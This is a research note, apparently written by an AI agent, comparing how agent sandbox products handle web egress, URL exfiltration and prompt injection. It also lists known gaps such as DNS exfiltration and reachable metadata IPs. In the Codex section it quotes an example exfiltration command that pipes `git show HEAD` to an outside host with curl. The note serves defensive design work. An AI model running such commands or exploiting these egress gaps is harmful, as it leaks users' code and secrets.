# Open read egress in other agent sandboxes: who owns URL exfiltration and prompt injection

Question: How do other agent sandbox projects handle open web read egress? Does the field agree that the MCP gateway and the LLM gateway own prompt injection and URL exfiltration, and the agent sandbox does not?

Date: 2026-11-28. This note adds to `zazzy-humming-hejlsberg-agent-a6b9e8963efc22e5b.md` (risk-to-layer map for this repo). It does not repeat that note.

Evidence tags:

- **[repo]**: a file in this repo.
- **[primary]**: I read the source text. The URL is given.
- **[search]**: a WebSearch summary only. The proxy blocks the host. Read the page before you publish.
- **[inference]**: my own conclusion. No source says it.

## Verdict

The belief is half right.

- **Prompt injection: the field agrees in part.** No sandbox project claims to detect injection in page text. They limit the damage and leave detection to the model, the client and the user. Two vendors also put an injection control in the network layer: Codex cloud and AgentCore Browser use a domain allowlist to cut exposure. [search]
- **URL exfiltration: the field disagrees.** No project names an MCP gateway or an LLM gateway as the owner. Every project that talks about exfiltration puts the control at the network egress point, which is the sandbox. When the egress opens, they give the rest of the risk to the user.
- **Two camps.** Coding-agent products (Codex, Claude Code, Docker Sandboxes, sandbox-runtime) deny egress by default. They treat the allowlist as the exfiltration control. General sandbox runtimes (microsandbox, Kubernetes agent-sandbox, E2B, Daytona Tier 3+) open the public internet by default. They block private ranges and metadata, and say that content leaving to a public host is out of scope.
- **GET-only is a known pattern, not an exfiltration fix.** Codex has a "limited" mode (GET, HEAD, OPTIONS). Docker added `--method` and `--path`. Strands Box rules can read the method. Nobody claims that GET-only stops data in a URL. The Docker requester says so directly.
- **The LLM gateway cannot see `curl` traffic.** It sees only model calls. The MCP gateway sees only MCP calls. A raw `GET` from the shell passes through neither. [inference]

So the field puts URL exfiltration on the sandbox while the sandbox can block it, and on the user after the sandbox opens it. It does not put it on a gateway.

## Comparison

| Project | Default egress | Method limits | Exfiltration stance (owner) | SSRF / metadata block | Source |
|---|---|---|---|---|---|
| Docker Sandboxes (local) | CLI asks for a preset: Open, Balanced, Locked Down. Docs recommend Balanced (deny plus a baseline allowlist). | Yes. `--method`, `--path`, `--query` on allow and deny rules. | Docs are silent. "Allowed network channels" can still affect you. User reviews output. | Not documented for TCP. UDP to local network is blocked. No shared host network. | [primary] docs.docker.com |
| Docker Sandboxes (cloud) | Account preset, same three values. | No. "HTTP method and path restrictions ... aren't supported." | Not stated. | Not stated. | [primary] |
| OpenAI Codex CLI proxy | Allowlist first. Global `*` is refused unless explicitly turned on. Network off by default in `workspace-write` [search]. | Yes. `mode = "limited"`: GET, HEAD, OPTIONS only. Needs MITM for HTTPS. | Sandbox: allow and deny lists, method mode. | Yes. Loopback, private and link-local, also by DNS lookup ("best-effort"). | [primary] `codex-rs/network-proxy/README.md` |
| OpenAI Codex cloud | Agent internet off by default. Presets: None, Common dependencies, All. | Yes. GET, HEAD, OPTIONS option. | Docs name injection and exfiltration as risks. Fix: fewer domains and methods, review logs. Sandbox setting plus user. | Not found. | [search] developers.openai.com |
| Claude Code sandbox (local) and sandbox-runtime | Deny all. `allowedDomains` starts empty. | No setting. Library callback `filterRequest` after experimental TLS termination. | User: "responsible for ensuring they only allow trusted domains". | Yes. Loopback, link-local (incl. `169.254.169.254`), own addresses, other metadata IPs. Private ranges only on opt-in. | [primary] code.claude.com, sandbox-runtime README |
| Claude Code cloud | Limited (default allowlist). Full means any domain. | No. | Anthropic API stays open even at None, "which may allow data to exit the VM". | Not on these pages. | [primary] code.claude.com |
| microsandbox | Public internet open. Inward denied. | None documented. | Out of scope: "controls where data can go, not what the far side does with it". | Yes. RFC 1918, CGNAT, ULA, loopback, link-local, metadata, host. Rebind check. | [primary] `docs/security/*.mdx` |
| Strands Box | Engine is default deny. Starters: Open, Scoped, Locked. Open allows any host, HTTP and WebSocket. | Yes. Rules read `context.input.method` on `http:request`. | Sandbox policy, decided "outside the model". MCP calls use the same engine. | Open: loopback and link-local only. LAN is reachable. Scoped and Locked block no metadata. | [primary] `strands-agents/box` |
| AWS AgentCore Code Interpreter | Sandbox mode (S3 only), Public, VPC. System ARN uses "the most restrictive" options. CDK default is Public [search]. | No. | AWS points to VPC mode with Network Firewall or DNS Firewall [search]. DNS exfiltration in Sandbox mode, fixed 2026-04-15 [search]. | Not stated. | [primary] modes, [search] rest |
| AWS AgentCore Browser | Public or VPC. | No. | Network Firewall SNI allowlist and Chrome `URLAllowlist`. Reason given: prompt injection can send the agent to other sites. | Not stated. | [search] AWS blog |
| Kubernetes agent-sandbox | Managed NetworkPolicy: egress to the public internet. | No (L3/L4 NetworkPolicy). [inference] | Threat model does not mention exfiltration or injection. | Yes. RFC 1918 and `169.254.0.0/16`. Router blocks metadata IPs. | [primary] `docs/security/threat_model.md` |
| E2B | Internet on by default. | Not found. | Not found. | Private and link-local blocked. | [search] e2b.dev |
| Daytona | Tier 1-2: allowlist only. Tier 3-4: full internet. | Not found. | Not found. | Not found. | [search] daytona.io |
| Cloudflare Sandbox SDK | `enableInternet`. HTTPS interception off by default, so `deniedHosts` does not block HTTPS. | Custom code in an outbound handler can deny requests. | Not found. | Not found. | [search] developers.cloudflare.com |

## Per-project findings

### Docker Sandboxes (`sbx`)

| Claim | Source |
|---|---|
| "All outbound TCP traffic, including HTTP, HTTPS, and SSH, is blocked unless an explicit rule allows the destination." | [primary] https://docs.docker.com/ai/sandboxes/security/defaults/ |
| Presets: `allow-all` (Open), `balanced`, `deny-all` (Locked Down). "If no preset is set, the CLI prompts you to choose one." | [primary] https://docs.docker.com/ai/governance/local/network-rules/ |
| Balanced: "Default deny, with a baseline allowlist covering AI provider APIs", package managers, code hosts, registries, cloud services. Docs call it "a good starting point". | [primary] https://docs.docker.com/ai/governance/local/ |
| "The default allowed domains include broad wildcards", for example `*.googleapis.com`. | [primary] https://docs.docker.com/ai/sandboxes/security/ |
| HTTP rules take methods, a host and path patterns. "An HTTP allow can't reopen a denied host." | [primary] https://docs.docker.com/ai/governance/reference/network-rules/ |
| "A connection it can't inspect ... is blocked rather than evaluated." | [primary] same page |
| "A denied host can still be reachable when it shares an IP address with an allowed host." | [primary] same page |
| Cloud sandboxes: "HTTP method and path restrictions ... aren't supported." | [primary] https://docs.docker.com/ai/sandboxes/cloud/network-policy/ |
| "The agent's actions can still affect you through explicitly shared resources and allowed network channels." No text on exfiltration or prompt injection. | [primary] https://docs.docker.com/ai/sandboxes/security/ |
| User duty: "Treat sandbox-modified workspace files the same way you would treat a pull request from an untrusted contributor." | [primary] https://docs.docker.com/ai/sandboxes/security/isolation/ |
| MCP policy is "enforced on the MCP gateway path, separate from the HTTP/HTTPS network proxy." | [primary] https://docs.docker.com/ai/sandboxes/architecture/ |
| The old `docker-sbx` branch of this repo used host-only `allow` entries and one `deny` for `DELETE /repos/**` on `api.github.com`. | [repo] `git show docker-sbx:.sbx/kits/policy/policy.yaml` |

Position: Docker gives MCP to the gateway and network to the proxy. It says nothing about who owns URL exfiltration.

### OpenAI Codex

| Claim | Source |
|---|---|
| The proxy "enforces an allow/deny policy and a 'limited' mode intended for read-only network access." | [primary] https://github.com/openai/codex/blob/main/codex-rs/network-proxy/README.md |
| "In 'limited' mode, only `GET`, `HEAD`, and `OPTIONS` are allowed. HTTPS `CONNECT` requests ... require MITM to enforce limited-mode method policy; otherwise they are blocked." | [primary] same |
| "If `domains` has no `allow` entries, requests are blocked." "The global `*` wildcard is only accepted when explicitly enabled." | [primary] same |
| "Deny wins: `domains` entries marked `deny` always override the allowlist." | [primary] same |
| With `allow_local_binding = false`, the proxy blocks loopback and private and link-local ranges. "Hostnames that resolve to local/private IPs are still blocked even if allowlisted (best-effort DNS lookup)." | [primary] same |
| "DNS rebinding is hard to fully prevent ... enforce network egress at a lower layer too." | [primary] same |
| `wss://` goes through `CONNECT`, and "those CONNECT targets still go through the same host allowlist/denylist checks." The README does not say if limited mode refuses a WebSocket upgrade. | [primary] same |
| "Audit events intentionally avoid logging full URL/path/query data." | [primary] same |
| Local Codex: network is off by default in `workspace-write`. | [search] https://learn.chatgpt.com/docs/agent-approvals-security |
| Web search uses an OpenAI cache by default. This "reduces exposure to prompt injection from arbitrary live content." | [search] same |
| Cloud: agent internet off by default. On: domain allowlist (None, Common dependencies, All) and a GET/HEAD/OPTIONS option. | [search] https://developers.openai.com/codex/cloud/internet-access/ |
| Cloud docs name prompt injection and "exfiltration of code or secrets" as risks. Fix: allow only needed domains and methods, review output and the work log. Example attack: `git show HEAD \| curl -s -X POST --data-binary @- https://httpbin.org/post`. | [search] same |

Position: Codex treats method and domain limits in the sandbox proxy as the exfiltration control. It treats cached search (a tool-side control) as the injection control for search. Codex is the closest match to the user's view for injection, and the farthest from it for exfiltration.

### Anthropic: Claude Code sandbox, sandbox-runtime, cloud sessions

| Claim | Source |
|---|---|
| "Uses an allow-only pattern - all network access is denied by default." | [primary] https://github.com/anthropics/sandbox-runtime/blob/main/README.md |
| Before it dials an allowed hostname, the proxy drops loopback, link-local (`169.254.0.0/16`), metadata IPs outside link-local (`100.100.100.200`, `168.63.129.16`, `fd00:ec2::/32` and others) and the host's own addresses. | [primary] same, "Resolved-address check" |
| "Private-use space is not denied by default because allow-listing an intranet hostname is legitimate." `deniedResolvedAddresses` adds it. | [primary] same |
| "It does not otherwise inspect the traffic ... users are responsible for ensuring they only allow trusted domains in their policy." | [primary] same, "Security Limitations" |
| "Even with domain allowlists, exfiltration vectors may exist." A custom MITM proxy can "filter specific API calls". | [primary] same |
| `network.filterRequest` sees decrypted requests when experimental `tlsTerminate` is on. It is a library hook, not a settings key for method rules. | [primary] same |
| Claude Code: `allowedDomains` starts empty. A bare `*` is documented only for `WebFetch(domain:...)` rules. | [primary] https://code.claude.com/docs/en/sandboxing |
| Cloud levels: None, Limited (default allowlist), Full ("Any domain"). No method option. | [primary] https://code.claude.com/docs/en/cloud-environments |
| GitHub, MCP connectors, network-secret hosts and the Anthropic API bypass the cloud allowlist. | [primary] same |
| "When running with network access disabled, Claude Code can still communicate with the Anthropic API, which may allow data to exit the VM." | [primary] https://code.claude.com/docs/en/claude-code-on-the-web |

Position: the sandbox owns host limits. The user owns the choice of hosts and the residual exfiltration risk. Anthropic names its own API as an exit path that no level closes.

### microsandbox (`superradcompany/microsandbox`)

| Claim | Source |
|---|---|
| "With no custom policy, a sandbox can reach the public internet and nothing inward." | [primary] https://github.com/superradcompany/microsandbox/blob/main/docs/security/network.mdx |
| Denied by default: RFC 1918, CGNAT, IPv6 ULA, loopback, link-local, `169.254.169.254`, the host. | [primary] same |
| DNS rebinding check, DNS-to-IP pinning, SNI and `Host` match "preventing domain-fronting". | [primary] same |
| Out of scope: "What an allowed destination does with your data ... The model controls *where* data can go, not what the far side does with it." | [primary] https://github.com/superradcompany/microsandbox/blob/main/docs/security/overview.mdx |
| "Pick a network policy that matches your threat model. ... high-stakes workloads often want deny-by-default." | [primary] same, "Your responsibility" |
| A secret goes only to its allowed host. "Hard-coded-IP and SNI-spoof exfiltration attempts don't receive the injection." | [primary] https://github.com/superradcompany/microsandbox/blob/main/docs/security/secrets.mdx |
| No HTTP method rule appears in the networking or security docs that I read. | [primary] absence in `docs/networking/overview.mdx`, `tls.mdx` |

Position: open public reads are the default. The sandbox owns SSRF and secret binding. The user owns what leaves to a public host.

### Strands Agents: Box (`strands-agents/box`)

| Claim | Source |
|---|---|
| "Box checks each shell command, network request, and MCP tool call against your policy before it happens, and it does that outside the model, where nothing the agent reads can change the answer." | [primary] https://github.com/strands-agents/box/blob/main/README.md |
| Open starter: "the agent can reach any host on the internet, so it can search the web, read docs, and fetch packages." | [primary] https://github.com/strands-agents/box/blob/main/resources/policies/open/README.md |
| Open starter has separate permits for `net:connect`, `http:request` and `websocket:connect`. After a WebSocket opens, "policy decides nothing more". | [primary] same, and `open/policy.dw` |
| Open starter forbids loopback and link-local. "Hosts on your local network are reachable." Some metadata IPs outside link-local stay reachable. | [primary] same |
| "Core has no compiled metadata or link-local deny list." "A box has this protection only if its policy contains the forbids." | [primary] https://github.com/strands-agents/box/blob/main/docs/design/decisions.md |
| A rule can bind a credential to one host and one method: `context.input.method == "POST"`. | [primary] https://github.com/strands-agents/box/blob/main/docs/user/policy.md |
| "An exfiltration guard has the same limitation: one keyed on reading content does not fire when the data leaves through a metadata read or a directory listing." | [primary] `decisions.md` |
| Limitations page: use the Scoped or Locked policy "so the agent reaches only the hosts that your packs and profile allow" before you turn prompts off. | [primary] https://github.com/strands-agents/box/blob/main/docs/cli/limitations.md |

Position: Box merges the sandbox, the network gate and the MCP gate in one policy engine. It does not split the job between a sandbox and separate gateways.

### AWS: Bedrock AgentCore

| Claim | Source |
|---|---|
| Code Interpreter modes: Sandbox ("limited external network access to AWS services ... can access Amazon S3"), Public ("introduces potential security considerations"), VPC. | [primary] https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/code-interpreter-resource-management.html |
| System ARNs "have default configuration with the most restrictive options." | [primary] same |
| The CDK construct defaults to PUBLIC. | [search] https://docs.aws.amazon.com/cdk/api/v2/docs/aws-cdk-lib.aws_bedrockagentcore-readme.html |
| BeyondTrust found DNS A/AAAA exfiltration in Sandbox mode. AWS first changed only the docs, then fixed it on 2026-04-15. AWS recommends VPC mode. | [search] https://www.beyondtrust.com/blog/entry/pwning-aws-agentcore-code-interpreter |
| Browser: domain filtering with Network Firewall (SNI allowlist) in a VPC. Reason: "agents can be tricked into navigating to unintended sites through prompt injection attacks." | [search] https://aws.amazon.com/blogs/machine-learning/control-which-domains-your-ai-agents-can-access/ |
| Browser proxy config "is not a network-level control". | [search] https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/browser-proxies.html |

Position: AWS puts both injection reach and exfiltration on the network layer (VPC, Network Firewall, DNS Firewall), which the customer runs.

### Kubernetes agent-sandbox (`kubernetes-sigs/agent-sandbox`)

| Claim | Source |
|---|---|
| Managed NetworkPolicy (default): "egress is restricted to the public Internet (blocking internal RFC1918 networks and cloud metadata endpoints)." | [primary] https://github.com/kubernetes-sigs/agent-sandbox/blob/main/docs/security/threat_model.md |
| A custom `networkPolicy` "completely replaces the Secure Default rules." | [primary] https://github.com/kubernetes-sigs/agent-sandbox/blob/main/examples/policy/network-policy-management/README.md |
| The router blocks metadata IPs, but "this IP-class check is currently the *only* SSRF defense." | [primary] threat model |
| The threat model has no entry for exfiltration or prompt injection. | [primary] absence |

### E2B, Daytona, Cloudflare Sandbox SDK

| Claim | Source |
|---|---|
| E2B: outbound internet on by default. `allowInternetAccess=false` equals `denyOut: 0.0.0.0/0`. Private and link-local ranges are blocked. | [search] https://e2b.dev/docs/sandbox/internet-access |
| Daytona: Tier 1-2 reach only an allowlist of essential services. Tier 3-4 have full internet by default. | [search] https://www.daytona.io/docs/en/network-limits/ |
| Cloudflare: `interceptHttps` defaults to false, so `deniedHosts` and handlers apply only to plain HTTP. Outbound handlers can deny requests in code. | [search] https://developers.cloudflare.com/sandbox/guides/outbound-traffic |

## Relevant issues

| Issue | Status | What it asks | Maintainer answer |
|---|---|---|---|
| [docker/sbx-releases#239](https://github.com/docker/sbx-releases/issues/239) "Layer-7 egress policy — per-host HTTP method and path rules" | Closed, completed, 2026-10-24 | GET/HEAD-only hosts, git push block by path. The requester writes: "GET-only is not a hard exfiltration boundary (data can ride in query strings)". | A member (`kiview`): in backlog. Closing comment (`ericcurtin`, shown as non-member): `--method` and `--path` ship in v0.50.0-rc1. |
| same issue, user comment | — | One user ran squid with ssl-bump and GET/HEAD tiers. Without method rules, "any allowlisted registry or docs host is now also an upload sink". They also say a GET-only rule should refuse a WebSocket upgrade. | No maintainer reply to that point. |
| [openai/codex#51099](https://github.com/openai/codex/issues/51099) "Allow the network proxy to allow only HTTP GET requests from given websites" | Open, 0 comments | Per-site GET-only "would greatly limit the possibility of data sensitive leaking". | None. Limited mode exists, but it applies to the whole profile. [inference] |
| [superradcompany/microsandbox#675](https://github.com/superradcompany/microsandbox/issues/675) "Prevent DNS exfiltration from sandboxes" | Closed, completed, via PR #694 | DNS lookups to unlisted domains leak data. Cites the AgentCore case. | Fixed: "subject dns queries to egress policy". |
| [superradcompany/microsandbox#518](https://github.com/superradcompany/microsandbox/issues/518) presets for host and private access | Closed | A user asked for deny-all as the default. | Members proposed `allow-public` as the default policy. |
| [strands-agents/box#177](https://github.com/strands-agents/box/issues/177) opt-in denylist setup | Open | An easy allow-all-except setup. It asks to keep default-deny as the default. | None yet. |
| [anthropics/claude-code#53511](https://github.com/anthropics/claude-code/issues/53511) decouple WebFetch domain permissions from the sandbox allowlist | Closed by a bot (inactive) | Title only read. | None. |
| [anthropics/claude-code#76359](https://github.com/anthropics/claude-code/issues/76359) tool output injection that tries credential exfiltration | Closed by a bot (inactive) | Title only read. | None. |
| [anthropics/claude-code#109745](https://github.com/anthropics/claude-code/issues/109745) pass `deniedResolvedAddresses` to sandbox-runtime | Open | Title only read. Private-range SSRF block in Claude Code settings. | None seen. |
| `anthropics/sandbox-runtime` issues | — | Issue search returned 0 results for every query. | Not checked. |

## What this means for the belief

- **Agree:** injection detection is not the sandbox's job. No project tries it. Tool-side controls (Codex cached search, the WebFetch summary step from the prior note) sit outside the sandbox. [primary] [search]
- **Disagree:** no project gives URL exfiltration to an MCP or LLM gateway. Docker states that MCP policy and network policy are separate paths. A `curl` GET uses the network path. [primary] [inference]
- **Disagree:** the projects that open public egress by default all keep an inward block (private ranges, metadata) in the sandbox. Two add DNS limits (microsandbox #675, the AgentCore fix). [primary] [search]
- **Agree, with a condition:** after the sandbox opens reads, the field gives the residual exfiltration risk to the user, as an accepted risk. microsandbox, sandbox-runtime and Claude Code say this in plain words. [primary]
- **New point:** Box keeps WebSocket as its own action, separate from HTTP requests. The Docker issue asks the same. This supports the WebSocket test in the prior note. [primary]

## Gaps

- **WebFetch quotes.** A small model extracts the WebFetch text from docs.docker.com, code.claude.com and docs.aws.amazon.com. I tagged those quotes [primary], but a summarizer stands between me and the page. The GitHub files I read as raw text.
- **Codex cloud docs.** The proxy blocks developers.openai.com and learn.chatgpt.com. All Codex cloud claims are [search].
- **E2B, Daytona, Cloudflare, AgentCore Browser, BeyondTrust.** All [search].
- **Docker default preset.** The docs do not say which preset is the default. The CLI asks.
- **Codex limited mode and WebSocket.** The README does not say if a WebSocket upgrade passes in limited mode.
- **sandbox-runtime issues.** GitHub issue search gave no results. I could not check maintainer answers there.
